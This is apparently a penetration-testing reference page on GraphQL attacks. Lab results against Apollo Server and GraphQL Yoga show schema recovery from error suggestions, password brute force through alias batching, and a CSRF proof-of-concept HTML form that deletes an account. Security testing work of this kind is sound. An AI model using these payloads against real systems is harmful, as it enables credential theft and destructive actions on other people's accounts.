# GraphQL

{% hint style="info" %}
Reproduced in a lab against Apollo Server 5.5.2 and GraphQL Yoga 5.24.6 (graphql-js 16.15.0), both with introspection disabled and default settings otherwise. Responses shown are the real ones.
{% endhint %}

## Find the endpoint

`__typename` is answered even when introspection is disabled, so it confirms a GraphQL endpoint with one request.

```bash
curl -s -X POST -H 'Content-Type: application/json' -d '{"query":"{__typename}"}' https://target/graphql
#{"data":{"__typename":"Query"}}
```

## Schema recovery with introspection disabled

Both servers reject `__schema` and `__type`, but the validation errors still describe the schema.

### Field, argument and type names from suggestions

```bash
#Root field
{"query":"{systemHealt}"}
#Cannot query field "systemHealt" on type "Query". Did you mean "systemHealth"?

#Mutation
{"query":"mutation{deleteAccoun(id:1)}"}
#Cannot query field "deleteAccoun" on type "Mutation". Did you mean "deleteAccount"?

#Argument
{"query":"{user(idd:1){id}}"}
#Unknown argument "idd" on field "Query.user". Did you mean "id"?

#Type name, through an inline fragment
{"query":"{me{...on Use{id}}}"}
#Unknown type "Use". Did you mean "User"?
```

Suggestions only appear when the guess is close to a real name: `{me{passwor}}` returned no suggestion for the field `passwordResetToken`. Use a wordlist of full words rather than prefixes.

### Arguments and types from required-argument errors

```bash
#Call a field with no arguments
{"query":"mutation{login{ok}}"}
#Field "login" argument "username" of type "String!" is required, but it was not provided.
#Field "login" argument "password" of type "String!" is required, but it was not provided.

#Ask for an object field without a selection: tells you its type
{"query":"{me}"}
#Field "me" of type "User" must have a selection of subfields. Did you mean "me { ... }"?
```

## Brute force in a single request (alias batching)

Aliases let the same field run many times in one HTTP request, so limits counted per request do not apply. Worked on both servers.

```bash
{"query":"mutation{a:login(username:\"admin\",password:\"0000\"){ok} b:login(username:\"admin\",password:\"7291\"){ok token} c:login(username:\"admin\",password:\"1111\"){ok}}"}
#{"data":{"a":{"ok":false},"b":{"ok":true,"token":"jwt"},"c":{"ok":false}}}
```

Array batching (`[{"query":...},{"query":...}]`) is rejected by default on both: `Operation batching disabled.` (Apollo), `Batching is not supported.` (Yoga).

## CSRF

Requests a browser can send cross-site without a preflight: GET, and POST with `application/x-www-form-urlencoded`, `multipart/form-data` or `text/plain`.

| Request | Apollo Server 5.5.2 | GraphQL Yoga 5.24.6 |
| --- | --- | --- |
| GET query | Blocked (CSRF prevention) | **Executed** |
| GET mutation | Blocked | Blocked (`Can only perform a mutation operation from a POST request`) |
| POST `application/x-www-form-urlencoded` mutation | Blocked | **Executed** |
| POST `multipart/form-data` mutation | Blocked | **Executed** |
| POST `text/plain` mutation | Blocked | No response body |

```bash
#Yoga: mutation executed from a plain HTML form body
curl -s -X POST --data-urlencode 'query=mutation{deleteAccount(id:1)}' https://target/graphql
#{"data":{"deleteAccount":true}}

#Yoga: multipart
curl -s -X POST -F 'operations={"query":"mutation{deleteAccount(id:1)}"}' -F 'map={}' https://target/graphql
```

```html
<!-- CSRF proof of concept for a cookie-authenticated Yoga endpoint -->
<form action="https://target/graphql" method="POST">
  <input name="query" value="mutation{deleteAccount(id:1)}">
</form>
<script>document.forms[0].submit()</script>
```

* The HTML form was not run in a browser in the lab. The request it produces is the urlencoded POST tested with curl. The session cookie must be sent on a cross-site POST, which requires `SameSite=None` (cookies with `Lax` or `Strict` are not sent).
* Apollo only accepts the simple requests when a header such as `x-apollo-operation-name` is present, and a cross-site page cannot add it without a preflight.
